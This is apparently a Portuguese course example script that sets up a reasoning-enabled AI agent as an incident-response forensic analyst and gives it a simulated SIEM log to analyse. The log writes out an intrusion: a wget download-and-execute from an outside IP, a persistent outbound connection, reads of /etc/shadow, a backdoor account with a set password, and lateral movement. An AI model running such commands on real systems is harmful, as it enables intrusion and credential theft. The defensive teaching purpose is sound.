# exemplos/aula05/reasoning_agent.py
# Dia 5 — Reasoning: o agente pensa antes de responder (reasoning=True)
# Rode a partir da raiz:  uv run python exemplos/aula05/reasoning_agent.py
from dotenv import load_dotenv
from agno.agent import Agent
from agno.models.openai import OpenAIChat

load_dotenv()

# O reasoning é ativado pelo parâmetro reasoning=True do próprio Agent —
# não existe classe separada a importar.
agente = Agent(
    name="Analista Forense",
    model=OpenAIChat(id="gpt-5.6"),
    description="Analista forense digital especializado em resposta a incidentes.",
    instructions=[
        "Analise cada evidência individualmente antes de correlacionar",
        "Considere hipóteses alternativas antes de concluir",
        "Indique o nível de confiança da sua análise: ALTO | MÉDIO | BAIXO",
    ],
    reasoning=True,      # Ativa raciocínio passo a passo
    markdown=True,
)

# Cenário complexo que se beneficia de raciocínio profundo
cenario = """
Eventos detectados no SIEM — Servidor web prod-01 (192.168.10.5):

03:14:22 - SSH login bem-sucedido: root de 185.220.101.45 (RU)
03:14:58 - Comando: wget http://185.220.101.45/update.sh -O /tmp/.update
03:15:01 - Comando: chmod +x /tmp/.update && /tmp/.update
03:15:03 - Novo processo: /tmp/.update (PID 9821)
03:15:04 - Conexão TCP de saída: 185.220.101.45:4444 (persistente)
03:15:31 - Leitura: /etc/shadow, /etc/passwd
03:16:44 - Comando: useradd -m -s /bin/bash svc_monitor
03:17:02 - Comando: echo 'svc_monitor:P@ssw0rd123' | chpasswd
03:17:45 - Varredura interna: 192.168.10.0/24 porta 22 (de prod-01)
03:18:12 - SSH login bem-sucedido: svc_monitor de 192.168.10.5 → prod-db (192.168.10.15)

Contexto: prod-01 é servidor web público. prod-db contém dados de clientes.
prod-db não deveria ter comunicação SSH com prod-01.
"""

agente.print_response(
    f"Analise esta sequência de eventos e determine:\n"
    f"1. O que aconteceu (timeline da intrusão)?\n"
    f"2. Qual é o nível de comprometimento atual?\n"
    f"3. Quais ações imediatas devem ser tomadas?\n\n{cenario}",
    stream=True,
)
